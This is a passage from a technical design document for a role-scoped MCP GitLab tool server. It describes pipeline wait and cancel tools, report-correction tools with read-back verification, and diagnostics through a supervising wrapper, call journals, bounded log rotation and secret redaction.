closes the one no-tool-at-all gap left in this family: nothing could stop a RUNNING or STUCK
pipeline/job, only act on already-finished work. Each reads the target's CURRENT status first (the same
`GET .../pipelines/:id` / `GET .../jobs/:job_id` a precheck, not GitLab's own POST response shape) and
refuses, naming the actual status found, when it is already terminal — never a silent success — before
ever issuing the cancel `POST`; a nonexistent id 404s at that same precheck. One pipeline or one job per
call, by explicit id — no "cancel every pipeline on the branch", no cascade, no automation; the decision
to cancel stays the human's/Architect's); `job_play` (#427, Architect-only, same authority as the tools
immediately above — plays one manual/scheduled job, `POST .../jobs/:job_id/play`, the confirmed gap that
blocked the v2.0.11 release cut: `job_retry` is not a substitute, it 403s "Job is not retryable" against
a job that never ran. Same precheck-then-act shape as `job_cancel`: refuses, naming the actual status
found, when the job is not currently `manual`/`scheduled`, before ever issuing the `POST`. Does NOT
expose GitLab's own `job_variables_attributes` input — a deliberate decision recorded in the tool
module's own header, not a default; add it only once a real caller in this repository names the need);
`pipeline_wait` (agent-core Task #633, child of Issue #632 — READ_TOOLS, unlike every mutating tool in
this family: a read-only, BLOCKING call that returns once one pipeline reaches a terminal status, or
once its own timeout elapses, mirroring `tooling/pipeline-wait.sh`'s own already-tested semantics —
`tools/lib/pipeline-poll.cjs`'s own five-group classification (agent-core Task #638, child of Issue
#636), the single source both share: `success`; `failed`/`canceled`/`skipped` (outcome
`"non-success"`); `manual`/`blocked` (outcome `"awaiting-action"`, ALSO terminal — the pipeline has
finished everything it will ever do on its own and needs a deliberate act, not more waiting; the result
names the blocking job(s) in `"waitingJobs"`, `null` only when that extra read itself failed);
`scheduled`/`waiting_for_resource` (the `"delayed"` group — NOT terminal, still waited on like
`"running"` for now, but visible via `"statusGroup"` on every outcome including `"timeout"`); everything
else is `"running"`, including an unrecognized future status — never treated as terminal. `"timeout"` is
its own distinct outcome, never folded into `"non-success"` or `"awaiting-action"` — rather than a
second, independently-invented dialect. **NOT for the `mr_merge`
loop** — `mr_merge` itself now waits on its own pipeline-status leg AND its own declared-barrier-jobs
leg (agent-core Task #634, sharing this tool's own poll loop via `tools/lib/pipeline-poll.cjs` rather
than a second implementation), so a caller merging repeat-calls `mr_merge` between attempts, never this
tool (inserting `pipeline_wait` in between would be an extra tool per cycle for nothing) — if you are
about to merge, use `mr_merge`, not this wait; reach for this
tool when the wait itself is the point, not a step toward a merge — a release/tag pipeline watched for
findings, someone else's pipeline, CI on a branch nobody is about to merge. Resolves the pipeline either by numeric `pipelineId` or as one MR's own head
pipeline (`mrIid` — read ONCE at the start, never re-resolved mid-wait; refuses an MR carrying no head
pipeline at all), exactly one of the two required. **Repeat-calling is the intended, normal mode, not an
error path**: the 60s harness ceiling below is a virtue, not a limitation — every outcome (a terminal
status, a graceful `"timeout"`, or a harness-side abort this tool refuses to let a caller reach at all)
leaves the calling agent awake and mid-turn, so the session never goes silent with nothing scheduled to
wake it (the exact incident this Task traces back to), the same two-phase shape `mr_merge`'s own
barrier-job leg already ships this milestone. `"outcome": "timeout"` means "the pipeline is still
genuinely running (or delayed), here is its current state, call again with the same `pipelineId`" —
never "the wait failed"; the timeout payload already carries
`pipelineId`/`status`/`statusGroup`/`elapsedSeconds`/`pollCount`/`webUrl`, so a
repeat call needs no separate `pipeline_get` in between, and `elapsedSeconds` climbing across repeat
calls while `status`/`pollCount` do not move is the caller's own cross-check for a pipeline that is
stuck rather than merely slow.
`timeoutSeconds` defaults to 45s and is refused above a 55s cap — set from a MEASURED harness ceiling,
not an invented number: this project's own `.mcp.json` sets no per-server `"timeout"` override, so the
installed harness's own built-in default hard wall-clock limit per "tools/call" — 60000ms, read directly
off the installed `claude-code` CLI's own bundled source, confirmed by its own shipped description,
"Hard wall-clock limit per call; progress notifications do not extend it" — is the operative ceiling
today; a `timeoutSeconds` above that ceiling would never come back as this tool's own graceful
`"timeout"` outcome at all (the client aborts the call first), so this tool refuses it outright rather
than let a caller reach for a value that can never actually return. **Every poll sleep is clamped to
whatever time is actually left before the deadline** (`Math.min(pollIntervalSeconds * 1000, remainingMs)`,
never a fixed `pollIntervalSeconds`-long sleep regardless of how close the deadline already is) — fixed in
rework r2 after the Reviewer reproduced a legal call, `timeoutSeconds: 1, pollIntervalSeconds: 60`, that
used to block for the FULL 60s (the loop committed to the whole requested interval before ever
re-checking the deadline) and got hard-aborted by the harness with no graceful outcome at all, the exact
failure this tool exists to make impossible. With the clamp in place a real call can exceed its own
requested `timeoutSeconds` by at most one status-read round trip (typically sub-second against this
instance), whatever `pollIntervalSeconds` is — so `pollIntervalSeconds` needs no upper bound of its own,
and the existing `MAX_TIMEOUT_SECONDS` cap on `timeoutSeconds` alone is sufficient; the 45s default simply
leaves comfortable headroom under the 55s cap for several genuine polls before handing control back for a
repeat call, no longer load-bearing for correctness the way the cap's own 5s margin still is.
`tooling/pipeline-wait.sh` is untouched and still exists for a wait genuinely longer than this cap, or for
an agent that wants to keep working while it waits — see that script's own header and this tool's own
module header (`tools/pipeline-wait.cjs`) for the full account, including the direct measurement backing
the timeout default, the clamping fix, and the confirmation (an actual overlapping call against a real
`server.cjs` child process, not a re-reading of its dispatch code) that a slow `pipeline_wait` poll does
not starve a concurrent sibling `tools/call` on the same server process).

**Project CI/CD variable operations (#288, Architect-only):** `variable_list` (values omitted — see its
own header), `variable_get` (one named key, including its value), `variable_set` (create-or-update; the
sent value is never echoed back). No delete tool exists in this family — recorded as a deliberate,
written decision in each module's own header, not a silent absence. A bare `403` from any of the three
is rewritten (`context.cjs`'s `withPermissionFloorHint`) to name the real cause — a project role below
Maintainer, not a bad token (`field-notes.md` §6).

**Project settings operations (#353, Architect-only):** `project_settings_get` — reads exactly six fields
off `GET /projects/:id` (`merge_method`, `squash_option`, `remove_source_branch_after_merge`,
`only_allow_merge_if_pipeline_succeeds`, `only_allow_merge_if_all_discussions_are_resolved`, plus
`default_branch`), never the whole project object — the platform-enforced merge-gate/branch settings
the release plan's merge-gate-settings step re-checks against `project_params.md` at every release cut. Takes no
arguments at all (host/project come from the session's own context, #258); a deliberately narrow,
single-purpose read, never a generic "GET any project field" pass-through — the fence's own doctrine is
that a missing operation is a missing TOOL, never grounds to open a general channel (#248/#259).
`project_settings_set` (#627) — the write counterpart: the same five fields minus `default_branch`
(a different blast radius — protected-branch rules, every open MR's own target — deliberately not
reachable through a merge-gate setter), each optional, at least one required; only what is named is
sent, an unrecognized key is refused, and GitLab's own vocabulary is validated before any request. Reads
the settings once before the write and once after, and reports success from that read-back — never from
the write request's own status code alone; a field that fails to land is refused, naming the
before/requested/after values.

**Time-tracking operations (Task #675, Architect-only):** `time_tracking_get` reads a Task's billed time —
`timeStats` (`timeEstimateSeconds`, `totalSpentSeconds`) plus every individual timelog entry (`id` numeric,
`gid`, author `username`, signed `seconds` — a subtraction is a negative entry — `spentAt`, `summary`,
`noteId`); takes `taskIid` only and is read-only. `time_tracking_correct` corrects it in exactly one of two
ways per call: `deleteTimelogId` deletes one entry by the numeric `id` the getter lists (an id that is not
one of THIS Task's own entries is refused before any write), or `adjustSeconds` adds a signed, non-zero
amount of seconds as a new entry with an optional `summary` (a subtraction larger than the current total is
refused before any write). **Every write is verified by read-back, never by the write's own status:** the
tool reads the Task's time tracking before and after and reports success only when the read-back shows
exactly the expected change (the entry gone and the total/count moved by exactly that entry; or exactly one
new entry carrying the sent seconds/summary and the total moved by exactly that amount). Anything else is a
refused result naming both totals — never reported as success; a concurrent billing by someone else between
the two reads would surface the same way. Which GitLab API does what was measured live on this CE instance
(19.2.0), not assumed: REST has no list or delete for individual timelogs (`.../timelogs` and
`.../spent_time` are 404; only the totals-only `time_stats` exists), so listing and deleting go through
GraphQL (`Issue.timelogs`, `timelogDelete`), while a signed adjustment goes through REST `add_spent_time`
with an explicit `"<N>s"` duration because GraphQL `timelogCreate` refuses a negative amount. The full
record is in the header of `tools/lib/time-tracking.cjs`; the live read shape is pinned by the
`graphql-time-tracking` point in `scripts/contract-check.cjs`. This is the correction path for a Task whose
time was over-billed; a `/spend` quick action posted through `comment_post` is not one, since nothing there
confirms the effect.

**Cross-project operations (Architect-only):** `sibling_issue_create` — the one cross-project WRITE
`core/workflow.md` §7 grants: files a NEW Issue in a DIFFERENT project's tracker, named by full path
(`targetPath`), with labels set only at creation and limited to `kind::`, `repo::*` and the target
graph's own entry state. Its `repo::*` value is **read from the target's own declaration, never
inferred from its label listing** (#360,
replacing #322's original design, which never worked — not one successful call since it landed): a
`repo::*` label is group-level by construction (`core/workflow.md` §2), so `GET /projects/:id/labels`
(whose `include_ancestor_groups` defaults to true) returns every `repo::*` in the group on every project
in it, never just the target's own, and a count-based "exactly one" check refused every call, 100% of
the time. The tool instead reads the target's own committed `.mcp.json` off its default branch (an
ordinary GitLab API read — `GET /projects/:id/repository/files/.mcp.json/raw?ref=<default_branch>` —
never the sibling's own working tree, which may not even exist on this machine), specifically the
`MCP_GITLAB_REPO_LABEL` value every `mcpServers.*.env` block carries (`bootstrap.sh --mcp-repo-label`).
Every entry that declares the key must agree — a disagreement is a refusal, never a pick. The existence
check against the target's own label set is **kept**, but only as validation (catching a renamed or
stale label), never as the discovery mechanism. Every refusal names what to fix: no `.mcp.json` at the
target; the key declared nowhere; disagreeing declarations; a declared value that is not a `repo::*`
name; a declared label absent from the target's own labels. See `tools/sibling-issue-create.cjs`'s own
header for the full mechanics.

**Parking operations (durable "waiting for user" state):** `park_ask`; `park_answer` (posts the answer
comment, then adds `handoff::answered` as a second, sequential call — NOT one atomic request, #341; a
failure between the two is a refused tool result, never silent, but has NO in-family recovery tool — as
of #345, `label_add`/`label_remove`/`work_item_update`/`work_item_create` all structurally refuse the
whole `handoff::` family (before #345, `work_item_update`/`work_item_create` did not), so
recovery is a human/Architect action in the tracker itself, never a `park_answer` retry — see
`tools/park-answer.cjs`'s own header and `core/workflow.md` §11 for the exact failure window and
recordedFromChat detection gap). The direction signal for `status::awaiting-answer`, modelled on
`handoff::done`, is removed only by `status_transition`'s own resume-from-park coupling, below — that
removal side genuinely is one atomic request.

**Execution-report operations:** `report_open` (begin a Task's dispatch report); `report_get` (read);
`report_append_dispatch` (append one dispatch's live-recorded facts — role/kind/model; `started` is
stamped by this server's own clock at the instant the call is handled, never caller input, and `ended` is
always persisted `null` (window open) at append time — #349, superseding #337's weaker "accept a caller
value, cross-check it against a server clock" compromise; the token split may be left open, for a dispatch
still in flight — refuses an entry carrying any key other than role/kind/model plus the six token fields,
in particular a `started` or `ended` key, MR !331 review round 2 / #302 fold-in / #349: the same "refuse
rather than silently drop a stray key" rule its sibling below already enforces on a patch. Agent-core
Task #558, absorbing #555: before appending, auto-closes any OTHER `dispatches[]` entry whose window is
still open — from this server's own clock, marked `autoClosed: true`, the closed seq(s) if any coming
back as `closedSeqs`; `[]` in the ordinary, disciplined case where the previous round was already closed
explicitly, a safety net for a forgotten close, never the primary closing path);
`report_patch_dispatch` (#302 — the two-beat scheme's second beat: `patch.close: true` closes an
already-appended entry's window, `ended` stamped the same way `started` was — this server's own clock,
never caller input (#349) — and/or merges its measured token split, identified by `seq`, never appending a
new entry; a `close: true` call may also carry `closeDelayed`, an object naming the CAUSE
(`channel-outage`/`orchestrator-delay`/`other`) plus a mandatory non-empty `reason`, recording that THIS
close was delayed rather than genuine dispatch duration (#485, superseding #484's narrower
`outageDelayed` plain-string spelling), accepted only together with `close: true` in the same call — never
a substitute for the server-stamped `ended` itself, which stays exactly as stamped either way — refuses a
patch carrying any key other than `close`/`closeDelayed`/the six token fields, in particular a
caller-supplied `ended`, still refused as input regardless of whatever else the patch carries); `report_finalize` (mines route/timing/review/qa/pipelines/code from GitLab itself, unconditionally, on
every call, including `timing.closed` and the Task's own currently-active status segment — #477/#478: the
item's own `closed_at` when already closed at that moment, otherwise the call's own clock, off by no more
than the few seconds between finalizing the report and closing the Task; close and format — any
`dispatches[]` entry still open at finalize time is SWEPT rather than blocking the call: `ended` is set to
THIS call's own clock — an honest UPPER BOUND, agent-core Task #558, superseding #352's own "equal to
that entry's own `started`" zero-length answer, since under #558's design there is no next round left to
bound the window against by the time this sweep ever runs — and the entry is marked `autoClosed: true`
PLUS `finalizeUpperBound: true` (a NEW, distinct marker from the plain `autoClosed: true`
`report_append_dispatch`'s own auto-close writes above — the latter is a real measurement, this one is a
guess), then finalization proceeds; the bounded `seq`(s), if any, come back in the tool's own result field
`zeroedSeqs` (name kept from #352, meaning updated) — #352, superseding #302's MR !331 review round 1
original refusal, whose underlying reason (once `draft` flips to `false`, `report_patch_dispatch` refuses
forever on that entry) still holds and is recorded in `docs/task-report.md`, only the response changed from
a refusal to an automatic, visibly-marked close; #344: `fields` was REQUIRED — the mined-field object; an omitted
argument or an empty object were both refused, never silently accepted as "nothing to mine" (agent-core Task #702
made `fields` OPTIONAL: everything it carried is now derived from the project config or still refused by name, see
"Close-time configuration and derivations" above; a SUPPLIED empty object is still refused) — and so,
since #478, is the literal string `"none"` that #344 used to accept as that escape: mining is
unconditional now, so there is no longer a Task that argument can honestly declare has nothing to mine;
agent-core Issue #606 / Task #607: `code.tests_added` — the one `code` sub-field mining never computes at
all (no portable, mechanical "test method" definition exists across every stack this schema serves) — is
now REQUIRED at this call: an absent value is refused by name (`code-tests-added-required`), naming what
the caller must do (count the test methods the diff adds, pass `0` when the project has none) — "nobody
counted" is no longer a representable state. This sub-field, plus `review.cap`/`qa.cap`, are the ONLY
caller-supplied values this call actually honours; every other caller-supplied value for a field this
call mines is still validated then discarded. The three are declared together, by name, in
`tools/lib/report-schema.cjs`'s own `AUTHORED_SUBFIELDS` map — never a bespoke `if` per field;
#540: also RESOLVES a `dispatches[]` entry's own token split itself, before ever needing a caller's word
for whether it can be measured — the local dispatch-token-journal a `SubagentStop` hook already wrote at
dispatch end (`tooling/dispatch-token-journal.cjs`) first, the local sub-agent transcript directly second
(`tooling/mine-dispatch-tokens.cjs`'s own attribution, reused rather than re-derived), and, only when
neither has data, a machine-readable reason the tool writes itself onto `tokensUnavailable`
(`tools/lib/token-split-reason.cjs`'s own closed set) — never a refusal any more, and the free-text
`tokensUnavailable` ARGUMENT that used to accept a caller's own claim is gone outright, refused by name
if still passed. **`MCP_GITLAB_CLAUDE_PROJECTS_DIR`** overrides the root this resolution reads local
per-dispatch data from — `~/.claude/projects` by default, the same directory Claude Code itself writes
every session/sub-agent transcript under — used verbatim, no further lookup, the identical
"explicit override wins outright" contract `MCP_GITLAB_LOG_DIR`/`MCP_GITLAB_SECRETS_DIR` already have.
It exists for test isolation: this repository's own committed `tests/mcp-gitlab-report*.test.sh`
fixtures point it at a directory that deliberately never exists, so a test run never scans whatever
real local transcript history happens to sit on the machine it runs on. **Environment-only, never a
tool argument** — no tool in this family, `report_finalize` included, accepts a root or a path for this
in its own `inputSchema`, so a CALLER cannot use it to redirect the server at a directory of its own
choosing and feed it a fabricated measurement; only the server process's own environment, fixed before
that process starts, can move it); `report_correct_mined_fields` (#344 — the only way to change a mined field on an
ALREADY-finalized report: appends one entry to the report's own `corrections` array recording `at`
(server-stamped), the caller's `reason`, and both the superseded `from` and new `to` value for every
field touched — never a silent overwrite; refuses against a report still in draft); `report_correct_authored_text`
(#447, joined by `followUps` under #575 — a DISTINCT tool from `report_correct_mined_fields` immediately
above, for `adoptionEntryText`/`followUpsText`/`followUps` specifically: `adoptionEntryText`/`followUpsText`
are authored prose and `followUps` is their structured sibling (a list, not prose) — none of the three is
a mined computation over tracker history, so they get their own tool rather than stretching the "mined
fields" one to cover them — see `docs/task-report.md`'s Data Principles, and its own `followUps` decision
record, for the reasoning. Appends to the SAME `corrections` array, the
same `{at, reason, fields: {from, to}}` shape, via the same shared write mechanism; refuses against a
report still in draft, a missing/empty `reason`, or a `fields` object that is missing, empty, or names a
key other than `adoptionEntryText`/`followUpsText`/`followUps`); `report_correct_dispatch_entry` (#470 — a THIRD tool
sharing the same `corrections` array, for a `dispatches[]` entry's `role`/`kind`/`model`, identified by
its own `seq`: the only three fields a human types by hand at every dispatch, and the only ones with no
correction path before this tool — `started`/`ended` stay permanently uncorrectable eyewitness facts,
`seq` stays immutable, and the six token-split fields still move only through `report_patch_dispatch`;
this tool refuses all of those outright by name. Unlike its two siblings above, it applies to a **draft**
report too, not only an already-finalized one — a deliberate deviation, not an oversight: `role`/`kind`/
`model` are written live, long before finalize, and the motivating case was a typo caught a minute after
the entry was appended, on a report still open — requiring finalization first would be the wrong shape.
Refuses an unknown `seq`, a missing/empty `reason`, a missing/empty/unrecognized-key `fields` object, an
unrecognized `role`/`kind`/`model` (the same checks `report_append_dispatch` applies), and a no-op call
where every supplied value already equals what is stored); `report_correct_branch` (#517 — repairs an
already-stored `branch` value, the field `report_open` writes at open time: shares the SAME `corrections`
array and `{at, reason, fields: {from, to}}` shape as its three siblings above. Like
`report_correct_dispatch_entry`, and unlike `report_correct_mined_fields`/`report_correct_authored_text`,
it applies to a **draft** report too — the motivating case is a report that never successfully finalized
at all, since `report_finalize` mines the diff BEFORE it ever persists, so a bogus stored `branch` (the
literal string `"null"`/`"none"`, silently accepted before this Task) leaves the report stuck exactly as
`report_open` left it, with no other path to a "finalized" gate. `branch` accepts explicit `null` (this
Task never had one) or a real non-empty branch name, validated by the SAME `validateBranchArgument`
`report_open` itself now uses — refuses an empty/whitespace string and a case/whitespace-insensitive
`"null"`/`"none"` placeholder, so a correction can never land back in one of the same bogus shapes).

**The report schema is the runtime authority for report shape, not merely documentation (#486).** Every
report write path above goes through ONE chokepoint, `tools/lib/report-persist.cjs`'s `persistReport`:
it validates the assembled document against the shipped base schema
(`tooling/mcp-gitlab/schemas/kekrop-task-report-1.schema.json`) always, and — once `draft` is `false` —
against a second shipped schema, `kekrop-task-report-1-finalized.schema.json` (composed onto the base
file via `allOf` + a local `$ref`, adding only a stricter `required` list), before ever rendering or
writing the note; a non-conforming document is refused, never persisted. Both schemas are validated
through `schema-validate.cjs`'s own dialect, extended for this Task to cover `const`/`minimum`/
`minLength`/a schema-shaped `additionalProperties`/`allOf`/a local `$ref` — see that section's own
"Argument validation" text below for the full dialect. `report_finalize` additionally REFUSES (naming
the field) when mining leaves ANY of `route`/`timing`/`pipelines`/`code` null with no matching
`assertedFields` entry — the one escape when mining itself genuinely could not compute a value;
`assertedFields` maps a field name to `{value, reason}`, is refused outright when mining already
produced a real value, and persists only the reason (never the value a second time) as an additive
`report.assertedFields` record. This SAME non-null check for those four fields is also re-run
independently at `item_close` time, so `report_correct_mined_fields` cannot silently reopen the gap for
one of them after finalize. A stricter completeness bar on top of that — `review`/`qa` null only when
undispatched, `mr` null only when `outcome` is present, the token-split presence rule — is deliberately a
CLOSE-time gate ONLY, not a write-time one (so `report_correct_mined_fields`'s own interim-then-fix
workflow keeps working): `item_close`'s own Task arm is the one place it runs, refusing to close a Task
whose report is missing, still a draft, shape-invalid, or incomplete — see `docs/task-report.md`'s
"Completeness at close" for the full decision record.

Validation rules and the access-control matrix (which roles may call which tools, boundary checks on
label names, legal status transitions) are DATA defined in `tooling/mcp-gitlab/policy.cjs` — the single
source for the business rules that gate them. The matrix is actually ENFORCED by `server.cjs`'s own
`handleToolsCall`, which calls `policy.cjs`'s `checkToolPermission` for every `"tools/call"` before the
target tool's handler ever runs (#334) — before that, this data existed but nothing on the live call
path consulted it, so this section previously overstated the point by conflating "the rules are defined
here" with "the rules are enforced here".

**What is NOT covered by a tool (#439).** The families above are the covered surface; the answer to "what
still is not" lives in `docs/script-api.md` fenced block, not here — a
declared, mechanically-checked row per script under `tooling/`/`scripts/` that reaches this project's own
GitLab API directly, naming the endpoints, the credential, and WHY no tool covers it (a structural reason
that will never change, or a genuine gap another Task is tracking). `scripts/check-script-api-facts-drift.cjs`
fails the pipeline the moment a script starts reaching the API without a matching entry, or an existing
entry's declared execution context drifts from that script's own `Classified` header marker (#445) — see
that checker's own header for the full model, never restated here (`docs/instruction-authoring.md`).

## Lifetime and recovery

The server process lives exactly as long as the session that spawned it and holds no state worth
preserving between calls (`server.cjs`'s own header: "STATELESS BY DESIGN"). A restart — ending the
session, or simply losing the process to any other cause — is therefore always a valid recovery: there
is nothing to migrate, nothing to replay, and nothing a fresh process needs told that its own
environment (the `.mcp.json` entry) does not already carry.

## Diagnostics: the supervising wrapper and the call journal (Task #498)

**The problem this closes.** Before Task #498, `.mcp.json` launched `node server.cjs` directly: its
stderr went nowhere, its exit code was never observed by anything, and no tool call left any record at
all. On 2026-09-04 all seven role-scoped servers dropped in the same session and left zero evidence —
nothing distinguishing "the node process died" from "the process is alive and the client lost the pipe",
two different defects needing two different fixes. This Task does not fix that outage (deliberately —
its own origin Task names the eventual remedy, a supervising proxy or a different transport, as a
separate decision); it makes the next one diagnosable, and it closes a second, permanent gap that exists
even when nothing crashes: no record of which tool ran, with what outcome, or why a call was refused.

**Two pieces, two files each role's `.claude/logs/mcp-gitlab/` directory carries:**

1. **The supervising wrapper**, `tooling/mcp-gitlab/supervisor.cjs` — the command `.mcp.json` now
   launches instead of `server.cjs` directly (`command: "node", args: [".../supervisor.cjs"]`, both the
   consumer-vendored default and this repository's own source-tree entry, since this Task). It spawns
   the real `server.cjs` sitting next to it with `stdio: ['inherit', 'inherit', 'pipe']` — stdin/stdout
   are the SAME underlying file descriptor the wrapper's own already are, with no Node stream and no
   buffering layer in between, so the MCP protocol pipe is untouched and unbuffered, this Task's own hard
   requirement. Only stderr is captured: every line is redacted (see below), appended to
   `<role>-supervisor.log`, and mirrored to the wrapper's own stderr. The child's exit code and
   termination signal are recorded the moment the child actually exits (`[supervisor] child exited
   code=... signal=...`) — a deliberately killed child now leaves both in the log.
2. **The server's own call journal**, `tooling/mcp-gitlab/call-journal.cjs` — wired into `server.cjs`'s
   `handleToolsCall` at every one of its own exit points, PLUS one more point since Task #553 (see "A
   fourth surface" below): `main()`'s own stdin-close handler. One JSON line per event, appended to
   `<role>-journal.log`: `tool`, `server` (`mcp-gitlab-<role>`), `role`, `outcome`, `reason`, `durationMs`,
   `ts`, `mem` (the server process's `process.memoryUsage()` at write time: `rss`, `heapTotal`, `heapUsed`,
   `external`, `arrayBuffers`, integer bytes; `null` if sampling failed — for correlating silent
   `0xC0000409` crashes with memory growth). `outcome` reuses `server.cjs`'s own already-documented taxonomy verbatim (that file's header,
   "A REFUSED PRECONDITION IS A TOOL RESULT, NEVER A TRANSPORT ERROR"): `"ok"` (the handler ran, no
   error), `"refusal"` (the tool result carries `isError: true` — a handler's own business refusal OR the
   per-role permission gate refusing before the handler ever ran), `"error"` (a transport-level JSON-RPC
   error: unknown tool name, malformed `tools/call` params, an unrecognized/unset `MCP_GITLAB_ROLE`, a
   schema-validation failure, or a handler that threw).

**A third stream, shared with the hooks: the rule-hit journal (Task #719).** Every refusal this server hands
back — a handler's own, the per-role permission gate's (`permission-denied`), the schema check's
(`schema-invalid`) — also appends one line to `rule-hits.jsonl`, written by `tooling/rule-hit-journal.cjs`
(the same module every hook under `tooling/hooks/` writes through, so one report covers both). The rule id is
`<tool>:<rule>`; the rule name is read back out of the refusal text the tool already produced
(`tooling/mcp-gitlab/refusal-rule.cjs` — four existing shapes, `unclassified` when none matches), so a tool
that already names its rule needs no change. A line carries only allowlisted tokens (`schema`, `ts`, `rule`,
`source`, `kind`, `role`, `agent_id`, `session_id`) — never the arguments, the refusal text or anything a
secret could ride in — and a write failure never changes a response. Unlike the two streams above, its
directory is the MAIN checkout's `.claude/logs/` even from a dispatched worktree (override:
`RULE_HIT_JOURNAL_DIR`), so one project's hits are not fragmented per worktree. `node
tooling/rule-hit-report.cjs` prints hit counts, a block of protective rules (secrets, identity, destructive git, vendored writes) kept regardless of their hits, a "review" list of procedural rules with no hits, and repeat hits per session. The review list is printed only when the journal spans at least `--min-days` days between its first and last line (default 30); the header states the period covered and that rules held only by instruction text are not in the report.

**Where the files live (a project coordinate, `project_params.md`).** Default:
`.claude/logs/mcp-gitlab/`, relative to this process's own `cwd()` — the identical resolution base
`gitlab.cjs`'s `DEFAULT_SECRETS_DIR` already uses for `.claude/secrets/gitlab`, so it works the same way
in the main checkout and in a dispatched worktree alike. Override with `MCP_GITLAB_LOG_DIR` (used
verbatim, no further lookup, the same contract `MCP_GITLAB_SECRETS_DIR` already has). **Git-ignored** —
see `.gitignore`'s own `/.claude/logs/` entry.

**Bounded on disk, by construction (`tooling/mcp-gitlab/bounded-log.cjs`).** Both files above are
size-triggered, numerically-rotated log streams (`<file>`, `<file>.1`, ... `<file>.4`) sharing this
project's one fixed cap: **256 KiB per file, 5 files kept — a 1.25 MiB ceiling per stream.** Two streams
per role (`supervisor.log` + `journal.log`) means each role's own directory is bounded at **2.5 MiB**;
across the seven roles this repository provisions, the absolute worst case is a fixed, computable
**17.5 MiB total** — never an unbounded "write and hope" accumulation. A single line larger than the
whole per-file cap is truncated (with a `...[truncated]` marker) rather than written whole or dropped.
Proven, not asserted in prose: `tests/mcp-gitlab-bounded-log.test.sh` writes ~25x the cap's worth of raw
content through `appendBounded()` and asserts the total on-disk size across every rotated generation
never exceeds it, and that no generation beyond the kept count survives.

**No secret ever reaches either log — via TWO SEPARATE mechanisms, each covering a different case, never
one covering both.** This project's own PAT (`.claude/secrets/gitlab/<role>.pat`, read by
`gitlab.cjs`'s `createClient()`) is never in `process.env` at all — it lives only in a closure
(`ctx.token`) captured by that module's own `rest`/`graphql` methods (this file's own header, "Token
custody"). A `log-redact.cjs` scan of `process.env` therefore structurally cannot see it — that gap is
real, and closing it is NOT this file's job:

* **The PAT is kept out of both logs by `gitlab.cjs`'s own scrubbing, at the point each error is
  constructed** — `scrubDeep`/`scrubError` redact every literal occurrence of `ctx.token` from a
  successful result AND from a thrown error alike (including one embedded inside a URL or a reflected
  error body), before either ever leaves that module. A GitLab-client error therefore already carries no
  token by the time it reaches `handleToolsCall`'s `err.message` (journaled) or propagates into the
  supervised process's stderr (captured by the wrapper) — proven by `tests/mcp-gitlab-client.test.sh`.
* **`tooling/mcp-gitlab/log-redact.cjs` covers the separate, disjoint case: a secret-shaped value that
  IS present in `process.env`** — the CI/CD-variable-style credentials this project's own scripts export
  inline per `field-notes.md` §6/§7 (`GITLAB_TOKEN`, `CONTRACT_CHECK_TOKEN`, and siblings), never this
  server's own PAT. Every line written to either log file — the wrapper's captured child stderr, and the
  journal's own `reason` field — is passed through `redactSecrets()` first: any `process.env` value
  whose KEY looks secret-shaped (matching `token|secret|password|credential|private[-_]?key|\bpat\b`,
  case-insensitive) and is at least 6 characters long is replaced with `[REDACTED]` wherever it appears
  verbatim in the text, longest value first (so one secret being a substring of another never leaves a
  readable residue). Proven, not asserted: both `tests/mcp-gitlab-bounded-log.test.sh` (the redaction
  function directly) and `tests/mcp-gitlab-supervisor.test.sh` (a real subprocess, a secret-shaped env
  var, a fixture child that echoes its value to stderr, and an assertion the produced log file never
  carries the raw value) exercise this.

**The boundary, stated plainly, for whoever extends this later:** a token reaches a log line unredacted
only if it never passes through EITHER path above — never constructed as (or embedded in) a `gitlab.cjs`
error, AND never sitting in `process.env` under a secret-shaped key. A future credential path that
formats a token outside `gitlab.cjs` (a new client, a hand-rolled fetch), or that holds a secret in
`process.env` under a key `SECRET_KEY_PATTERN` does not match, is not covered by either mechanism and
needs its own scrub — extending `redactSecrets()`'s own env-value scan will not, on its own, close that
gap for a token that was never in the environment to begin with. This capturing-to-a-file mechanism is
itself the reason either pass matters now at all: before this Task a crash's stderr went nowhere
durable, so nothing it ever carried could accumulate on disk — capturing it to a file for the first time
is precisely why redaction on the way in cannot be optional.

**A logging failure never takes the server down.** `bounded-log.cjs`'s own `appendBounded()` never
throws — a missing/unwritable directory, a full disk, a rotation error all collapse to `{ok:false}` and
this one append is silently dropped; every other file on disk is left exactly as it was. Both
`supervisor.cjs` and `call-journal.cjs` call it from their own defensive wrapper on top, so a bug in
THEIR OWN logic cannot propagate into a crash either. Proven at both the unit level
(`tests/mcp-gitlab-bounded-log.test.sh`, `tests/mcp-gitlab-call-journal.test.sh`: an impossible log
directory — a path component that is itself a plain file — never throws) and the process level
(`tests/mcp-gitlab-supervisor.test.sh`: the same impossible directory, and the supervised child still
runs to completion and reports its real exit code, the log directory simply never getting created).

**Test-only override, never used in production:** `MCP_GITLAB_SUPERVISOR_CHILD_PATH` points
`supervisor.cjs` at a script other than the real `server.cjs` sitting next to it — the same shape
`server.cjs`'s own `MCP_GITLAB_TOOLS_DIR` override already has — so an oracle can force a deliberate exit
code, a deliberate self-signal, or a stderr line carrying a synthetic secret, none of which the real
server can be made to do on demand without a live GitLab call.

What this Task deliberately does NOT do: fix the 2026-09-04 outage itself. These two logs make the NEXT
one diagnosable — distinguishing a dead process from a lost pipe — the remedy (a supervising proxy, a
long-lived transport, or a second CLI transport) is a separate decision, made on the evidence this
Task's own logs will have collected by then.

### A third surface: Node's own crash report (Task #527)

**Why:** the one real crash `supervisor.cjs`'s own log ever recorded (Task #498's mechanism working
exactly as designed) still could not explain itself — a child dying with `code=3221226505`/`0xC0000409`,
`signal=none`, and no stderr line at all. `0xC0000409` is Node's own documented Windows exit code for a
**bare `process.abort()`/CRT fail-fast** — the same code a genuine V8 FatalError leaves too, except a
genuine V8 FatalError also prints a stderr line first, which this crash did not: the missing stderr line
is itself evidence this project's own originating incident was most likely the bare-abort shape, not one
Node's own engine detected. That distinction matters for what follows below, not just as trivia — see
the "Known limit" callout after point 3. Three gaps closed, all in `tooling/mcp-gitlab/supervisor.cjs`
and a new sibling module, `tooling/mcp-gitlab/report-guard.cjs`:

1. **Every supervisor-log line is now timestamped** (ISO-8601, prefixed on the way into the log file
   only — the mirrored live stderr copy stays a faithful, untouched passthrough), so a line can be
   placed on the same timeline as the journal's own per-call `ts`.
2. **The "starting" and "child exited" lines now name BOTH pids explicitly** —
   `supervisor_pid=`/`child_pid=` — and the "starting" line is written AFTER `spawn()` returns (so
